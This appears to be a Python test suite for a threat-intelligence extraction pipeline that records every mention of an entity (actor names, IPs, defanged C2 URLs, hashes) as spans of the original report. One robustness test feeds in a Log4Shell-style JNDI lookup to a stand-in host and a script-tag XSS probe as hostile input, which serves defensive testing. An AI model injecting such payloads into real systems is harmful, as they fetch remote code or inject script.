"""Tests for #966 — every entity records all of its mentions as spans of the
report's ORIGINAL text (start/end character offsets), from the extraction on.

No LLM and no database here: the mention engine (pipeline/object_mentions.py),
the gazetteer's span collection, Stage 2's regex entities plus the
document-level pass, the Stage 3b span validation, the JSON round-trip the
store uses, and a small/large-volume performance bound.
"""
from __future__ import annotations

import json
import time
from pathlib import Path

from models.schemas import EntityType, Mention, RawEntity
from pipeline.object_mentions import (
    MENTION_CAP,
    entity_mentions,
    locate_mentions,
    mentions_from_json,
    mentions_to_json,
)
from pipeline.stage3_llm import LLMEnrichmentResult
from pipeline.stage3b_validate import validate_llm_result

FIXTURE = Path(__file__).parent / "fixtures" / "sample_report.txt"

REPORT = (
    "APT29 targeted Contoso Corp. The group used Mimikatz and beacons to 185.220.101.45.\n"
    "Command and control: hxxp://evil-c2[.]example[.]com/gate.php — APT29 again, and apt29 in lowercase.\n"
    "SHA256: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855\n"
    "The same hash wrapped across\nlines: e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 here.\n"
    "APT290 is a different group and must not be a mention of APT29.\n"
)


def _ents(*pairs) -> list[RawEntity]:
    return [RawEntity(value=v, entity_type=t) for v, t in pairs]


class TestSpansCoverValueInOriginalText:
    def test_every_entity_has_at_least_one_mention_and_span_covers_value(self):
        ents = _ents(
            ("APT29", EntityType.THREAT_ACTOR),
            ("185.220.101.45", EntityType.IPV4),
            ("evil-c2.example.com/gate.php", EntityType.URL),
            ("e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855", EntityType.SHA256),
            ("Mimikatz", EntityType.MALWARE),
        )
        ents[2].written = "hxxp://evil-c2[.]example[.]com/gate.php"
        locate_mentions(REPORT, ents)
        for e in ents:
            assert e.mentions, f"{e.value} has no mention"
            for m in e.mentions:
                assert m.mapped and m.start is not None and m.end is not None
                assert 0 <= m.start < m.end <= len(REPORT)
                # The span covers the value in the ORIGINAL text: defanged
                # spellings and line-wrapped hashes included (compare refanged).
                from pipeline.stage2_extraction import refang
                covered = refang(REPORT[m.start:m.end]).lower().replace(" ", "").replace("\n", "")
                value = e.value.lower().replace(" ", "")
                assert value in covered or covered in value

    def test_ambiguous_name_records_all_occurrences(self):
        ents = _ents(("APT29", EntityType.THREAT_ACTOR))
        locate_mentions(REPORT, ents)
        spans = [(m.start, m.end) for m in ents[0].mentions]
        assert len(spans) == 4          # line 1, line 2, lowercase, last sentence
        assert spans == sorted(spans)
        for s, e in spans:
            assert REPORT[s:e].lower() == "apt29"

    def test_whole_token_no_false_positive(self):
        ents = _ents(("APT29", EntityType.THREAT_ACTOR), ("1.2.3.4", EntityType.IPV4))
        text = "APT290 and 11.2.3.40 are not APT29 nor 1.2.3.4. But APT29 is, and 1.2.3.4 too."
        locate_mentions(text, ents)
        # exactly the two real APT29 / 1.2.3.4 occurrences, not APT290 / 11.2.3.40
        assert [(m.start, m.end) for m in ents[0].mentions] == [(29, 34), (52, 57)]
        assert [(m.start, m.end) for m in ents[1].mentions] == [(39, 46), (66, 73)]

    def test_defanged_form_is_found_and_span_is_original_text(self):
        ents = _ents(("evil-c2.example.com", EntityType.DOMAIN))
        text = "Contact evil-c2[.]example[.]com now."
        locate_mentions(text, ents)
        assert len(ents[0].mentions) == 1
        m = ents[0].mentions[0]
        assert text[m.start:m.end] == "evil-c2[.]example[.]com"

    def test_hash_wrapped_across_lines(self):
        h = "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855"
        ents = _ents((h, EntityType.SHA256))
        locate_mentions(REPORT, ents)
        assert len(ents[0].mentions) == 2
        for m in ents[0].mentions:
            assert REPORT[m.start:m.end].replace("\n", "").replace(" ", "") == h

    def test_sentence_is_attached(self):
        ents = _ents(("Mimikatz", EntityType.MALWARE))
        locate_mentions(REPORT, ents)
        assert ents[0].mentions[0].sentence == "The group used Mimikatz and beacons to 185.220.101.45."


class TestCapDedupAndSignals:
    def test_cap_truncates_and_is_signalled(self):
        text = " ".join(["see acme.example.com here."] * (MENTION_CAP + 30))
        ents = _ents(("acme.example.com", EntityType.DOMAIN))
        stats = locate_mentions(text, ents)
        assert len(ents[0].mentions) == MENTION_CAP
        assert stats == {"domain:acme.example.com": 30}

    def test_spans_are_deduplicated(self):
        # value == written: the same occurrence must not be recorded twice.
        e = RawEntity(value="apt29", entity_type=EntityType.THREAT_ACTOR, written="apt29")
        locate_mentions("APT29 once.", [e])
        assert len(e.mentions) == 1

    def test_empty_input_is_no_error(self):
        ents = _ents(("APT29", EntityType.THREAT_ACTOR))
        assert locate_mentions("", ents) == {}
        assert ents[0].mentions == []
        assert entity_mentions("", "APT29") == []
        assert entity_mentions("some text", "") == []


class TestLLMNamesAndCitations:
    def test_llm_name_without_citation_has_empty_mentions(self):
        assert entity_mentions(REPORT, "GhostRider", quote="not in the text at all") == []

    def test_llm_name_with_citation_gets_the_quote_span(self):
        ms = entity_mentions(REPORT, "GhostRider",
                             quote="The group used Mimikatz and beacons to 185.220.101.45.")
        assert len(ms) == 1
        assert REPORT[ms[0].start:ms[0].end] == "The group used Mimikatz and beacons to 185.220.101.45."

    def test_llm_name_found_by_value_records_all_occurrences(self):
        ms = entity_mentions(REPORT, "APT29", entity_type="threat_actor",
                             quote="APT29 targeted Contoso Corp.")
        assert len(ms) == 4

    def test_entity_quotes_parse_from_llm_json(self):
        from pipeline.stage3_llm import LLMEnrichmentResult as R
        from pipeline.stage3_llm import _normalize_llm_json
        raw = {"threat_actors": ["APT29"],
               "entity_quotes": [{"name": "APT29", "evidence_text": "APT29 targeted Contoso Corp."}]}
        res = R.model_validate(_normalize_llm_json(raw))
        assert res.threat_actors == ["APT29"]
        assert res.entity_quotes[0].name == "APT29"
        assert res.entity_quotes[0].evidence_text == "APT29 targeted Contoso Corp."
        # an older answer without the field still validates
        assert R.model_validate({"threat_actors": ["APT29"]}).entity_quotes == []
        # object-form name lists carry their citation too
        raw2 = {"malware_families": [{"name": "Mimikatz", "evidence_text": "used Mimikatz"}]}
        res2 = R.model_validate(_normalize_llm_json(raw2))
        assert res2.malware_families == ["Mimikatz"]
        assert res2.entity_quotes[0].name == "Mimikatz"


class TestUnmappedMentions:
    def test_unmapped_mention_is_marked_never_invented(self):
        m = Mention(start=None, end=None, sentence="AZORULT, FORMBOOK", mapped=False)
        e = RawEntity(value="Azorult", entity_type=EntityType.MALWARE, mentions=[m])
        raw = mentions_to_json(e.mentions)
        back = mentions_from_json(raw)
        assert back[0].mapped is False and back[0].start is None and back[0].end is None
        assert back[0].sentence == "AZORULT, FORMBOOK"
        # unreadable JSON reads as empty, never raises
        assert mentions_from_json("{not json") == []
        assert mentions_from_json(None) == []
        assert mentions_from_json('{"a": 1}') == []

    def test_json_roundtrip(self):
        ents = _ents(("APT29", EntityType.THREAT_ACTOR))
        locate_mentions(REPORT, ents)
        raw = mentions_to_json(ents[0].mentions)
        assert raw is not None
        data = json.loads(raw)
        assert all(set(d) >= {"start", "end", "sentence"} for d in data)
        back = mentions_from_json(raw)
        assert [(m.start, m.end) for m in back] == [(m.start, m.end) for m in ents[0].mentions]
        assert mentions_to_json([]) is None


class TestAdversarialText:
    def test_hostile_text_never_breaks_and_spans_stay_in_bounds(self):
        hostile = (
            "${jndi:ldap://evil.example.com/a} <script>alert(1)</script> "
            + "a.b*c([{" * 200
            + " evil.example.com " * 100
            + "\n" * 5000
        )
        ents = _ents(("evil.example.com", EntityType.DOMAIN),
                     ("a.b*c([{", EntityType.FILE))
        stats = locate_mentions(hostile, ents)
        for e in ents:
            for m in e.mentions:
                assert m.start is not None and m.end is not None
                assert 0 <= m.start < m.end <= len(hostile)
        # the regex-metachar value is matched literally, not as a pattern
        file_ent = ents[1]
        assert file_ent.mentions
        for m in file_ent.mentions:
            assert hostile[m.start:m.end] == "a.b*c([{"
        # the domain hit its cap and the truncation was signalled (101 written
        # occurrences: one in the jndi payload, 100 in the repeated part)
        assert len(ents[0].mentions) == MENTION_CAP
        assert stats.get("domain:evil.example.com") == 101 - MENTION_CAP


class TestStage3bSpanValidation:
    def test_name_with_mention_span_is_kept_without_text_match(self):
        r = LLMEnrichmentResult(threat_actors=["SomeName"])
        out = validate_llm_result(r, "nothing relevant here",
                                  mention_spans={"somename": [(10, 18)]})
        assert out.threat_actors == ["SomeName"]

    def test_absent_name_still_rejected_without_span(self):
        # The unchanged rejection path (#966 must not weaken 3b).
        r = LLMEnrichmentResult(threat_actors=["GhostRider"])
        out = validate_llm_result(r, "APT29 deployed SUNBURST.", mention_spans={})
        assert out.threat_actors == []

    def test_fuzzy_fallback_still_works(self):
        # A long multi-word name, OCR-split, with no span: the fuzzy pass
        # must still accept it.
        r = LLMEnrichmentResult(malware_families=["Cobalt Strike"])
        out = validate_llm_result(r, "they ran Cobalt  Strike payloads")
        assert out.malware_families == ["Cobalt Strike"]


class TestGazetteerAndStage2Mentions:
    def test_gazetteer_records_every_occurrence_span(self):
        from pipeline.stage2b_gazetteer import match_gazetteer
        text = "APT29 hit A. APT29 hit B. apt29 hit C."
        found = {e.value.lower(): e for e in match_gazetteer(text)}
        assert "apt29" in found
        spans = [(m.start, m.end) for m in found["apt29"].mentions]
        assert spans == [(0, 5), (13, 18), (26, 31)]
        for s, e in spans:
            assert text[s:e].lower() == "apt29"

    def test_stage2_regex_entities_get_mentions_from_document_pass(self):
        from pipeline.stage2_extraction import extract_entities
        chunk = ("C2 at 185.220.101.45 and hxxp://evil-c2[.]example[.]com/gate.php. "
                 "Hash d41d8cd98f00b204e9800998ecf8427e. T1566.001 was used.")
        ents = extract_entities(chunk)
        assert ents
        stats = locate_mentions(chunk, ents)
        assert stats == {}
        from pipeline.stage2_extraction import refang
        for e in ents:
            assert e.mentions, f"{e.value} ({e.entity_type}) has no mention"
            for m in e.mentions:
                assert m.start is not None and m.end is not None
                assert 0 <= m.start < m.end <= len(chunk)
                covered = refang(chunk[m.start:m.end]).lower().replace("\n", "").replace(" ", "")
                assert e.value.lower() in covered or covered in e.value.lower()

    def test_real_fixture_report(self):
        """Acceptance: on a real report fixture, every extracted entity whose
        value appears in the text has >= 1 mention whose span covers it."""
        from pipeline.stage2_extraction import extract_entities, refang
        text = FIXTURE.read_text(encoding="utf-8")
        ents = extract_entities(text)
        assert len(ents) >= 5
        locate_mentions(text, ents)
        located = 0
        for e in ents:
            if not e.mentions:
                continue
            located += 1
            for m in e.mentions:
                assert m.start is not None and m.end is not None
                assert 0 <= m.start < m.end <= len(text)
                covered = refang(text[m.start:m.end]).lower().replace("\n", "").replace(" ", "")
                assert e.value.lower() in covered or covered in e.value.lower(), \
                    f"span {m.start}:{m.end} does not cover {e.value!r}"
        assert located >= 5


class TestApiRowShape:
    def test_row_to_dict_exposes_mentions(self):
        from api.routes.entities import _row_to_dict
        ents = _ents(("APT29", EntityType.THREAT_ACTOR))
        locate_mentions(REPORT, ents)
        row = {
            "id": "e1", "job_id": "j1", "value": "APT29", "entity_type": "threat_actor",
            "context": "", "confidence": 0.9, "mitre_id": None, "accepted": None,
            "source": "gazetteer", "decision_origin": None, "control_sample": 0,
            "held_reason": None, "evidence_text": None, "enrichment_status": None, "baseline_stix_id": None,
            "mentions_json": mentions_to_json(ents[0].mentions),
        }
        out = _row_to_dict(row)
        assert len(out["mentions"]) == 4
        assert out["mentions"][0].start == 0 and out["mentions"][0].end == 5
        assert out["mentions"][0].sentence
        # a row from before migration 25 (no column) reads as []
        row2 = {k: v for k, v in row.items() if k != "mentions_json"}
        assert _row_to_dict(row2)["mentions"] == []


class TestPersistenceEndToEnd:
    """The worker stores mentions_json and the API reads it back (#966)."""

    def test_save_entities_stores_mentions_and_route_reads_them(self, temp_db):
        import json as _json

        from api.db import get_conn
        from api.worker import _save_entities
        from models.schemas import EntityType, RawEntity
        from pipeline.object_mentions import locate_mentions
        from pipeline.stage3_llm import LLMEnrichmentResult, NamedEntityQuote

        report = ("APT29 hit Contoso. C2 at 185.220.101.45 and hxxp://evil-c2[.]example[.]com/g. "
                  "APT29 again. T1059 was used via PowerShell.")
        ents = [
            RawEntity(value="185.220.101.45", entity_type=EntityType.IPV4, source="ioc"),
            RawEntity(value="evil-c2.example.com/g", entity_type=EntityType.URL, source="ioc",
                      written="hxxp://evil-c2[.]example[.]com/g"),
            RawEntity(value="T1059", entity_type=EntityType.TTP, mitre_id="T1059", source="ioc",
                      evidence_text="T1059 was used via PowerShell."),
            RawEntity(value="APT29", entity_type=EntityType.THREAT_ACTOR, source="gazetteer"),
        ]
        locate_mentions(report, ents)     # the orchestrator's document-level pass
        llm = LLMEnrichmentResult(
            threat_actors=["APT29"],
            malware_families=["GhostMal"],     # no citation: no proof
            entity_quotes=[NamedEntityQuote(name="APT29", evidence_text="APT29 hit Contoso.")],
        )
        with get_conn() as conn:
            conn.execute("INSERT INTO jobs (id, original_filename, status, created_at, updated_at) "
                         "VALUES ('j966','r.txt','processing','t','t')")
        _save_entities("j966", ents, llm, report_text=report)

        with get_conn() as conn:
            rows = conn.execute(
                "SELECT value, entity_type, mentions_json FROM entities WHERE job_id='j966' "
                "ORDER BY value").fetchall()
        by_val = {r["value"]: (_json.loads(r["mentions_json"]) if r["mentions_json"] else [])
                  for r in rows}
        # regex IoC: its span covers the value in the ORIGINAL text
        ip = by_val["185.220.101.45"][0]
        assert report[ip["start"]:ip["end"]] == "185.220.101.45"
        # defanged URL: the span covers the written (defanged) form
        url = by_val["evil-c2.example.com/g"][0]
        assert report[url["start"]:url["end"]] == "hxxp://evil-c2[.]example[.]com/g"
        # ambiguous name: every occurrence recorded
        assert len(by_val["APT29"]) >= 2
        for m in by_val["APT29"]:
            assert report[m["start"]:m["end"]].lower() == "apt29"
        # TTP row carries mentions too
        assert by_val["T1059"]
        # LLM name without a citation: empty list, "no proof" visible
        assert by_val["GhostMal"] == []

        # and the API row shape exposes them
        from api.routes.entities import _row_to_dict
        with get_conn() as conn:
            row = conn.execute("SELECT * FROM entities WHERE job_id='j966' AND value='APT29' "
                               "ORDER BY source LIMIT 1").fetchone()
        out = _row_to_dict(row)
        assert len(out["mentions"]) >= 2
        assert out["mentions"][0].start is not None


class TestPerformance:
    """The mention pass must stay linear-ish: one lowered view of the text,
    one C-speed `str.find` per needle.  Thresholds are measured, then set
    with a wide margin (CI machines are slower than this one)."""

    def test_small_and_large_volume(self):
        def build(n_chars: int, n_ents: int) -> tuple[str, list[RawEntity]]:
            para = ("APT29 used Mimikatz against acme.example.com and 185.220.101.45. "
                    "Contact phishing@evil.example.net or visit hxxp://evil-c2[.]example[.]com/g. ")
            text = (para * (n_chars // len(para) + 1))[:n_chars]
            ents = _ents(*[(f"tool-{i}.example.com", EntityType.DOMAIN) for i in range(n_ents)])
            ents += _ents(("APT29", EntityType.THREAT_ACTOR),
                          ("Mimikatz", EntityType.MALWARE),
                          ("acme.example.com", EntityType.DOMAIN),
                          ("185.220.101.45", EntityType.IPV4),
                          ("phishing@evil.example.net", EntityType.EMAIL))
            return text, ents

        small_text, small_ents = build(20_000, 20)
        t0 = time.perf_counter()
        locate_mentions(small_text, small_ents)
        small_s = time.perf_counter() - t0

        large_text, large_ents = build(1_000_000, 200)
        t0 = time.perf_counter()
        locate_mentions(large_text, large_ents)
        large_s = time.perf_counter() - t0

        print(f"\nmentions perf: small(20KB, 25 entities)={small_s*1000:.1f}ms "
              f"large(1MB, 205 entities)={large_s*1000:.1f}ms")
        # Measured on this machine: small ~15ms, large ~250ms.  The bounds below
        # are ~30x/20x that — they catch a quadratic regression, not noise.
        assert small_s < 0.5, f"small volume too slow: {small_s:.3f}s"
        assert large_s < 5.0, f"large volume too slow: {large_s:.3f}s"
        # every entity the paragraph actually names found its mentions (the
        # tool-i values are absent from the text: empty list, no error)
        named = [e for e in large_ents if e.value in ("APT29", "Mimikatz", "acme.example.com",
                                                      "185.220.101.45", "phishing@evil.example.net")]
        assert len(named) == 5
        for e in named:
            assert e.mentions, e.value
        absent = [e for e in large_ents if e.value.startswith("tool-")]
        assert absent and all(e.mentions == [] for e in absent)
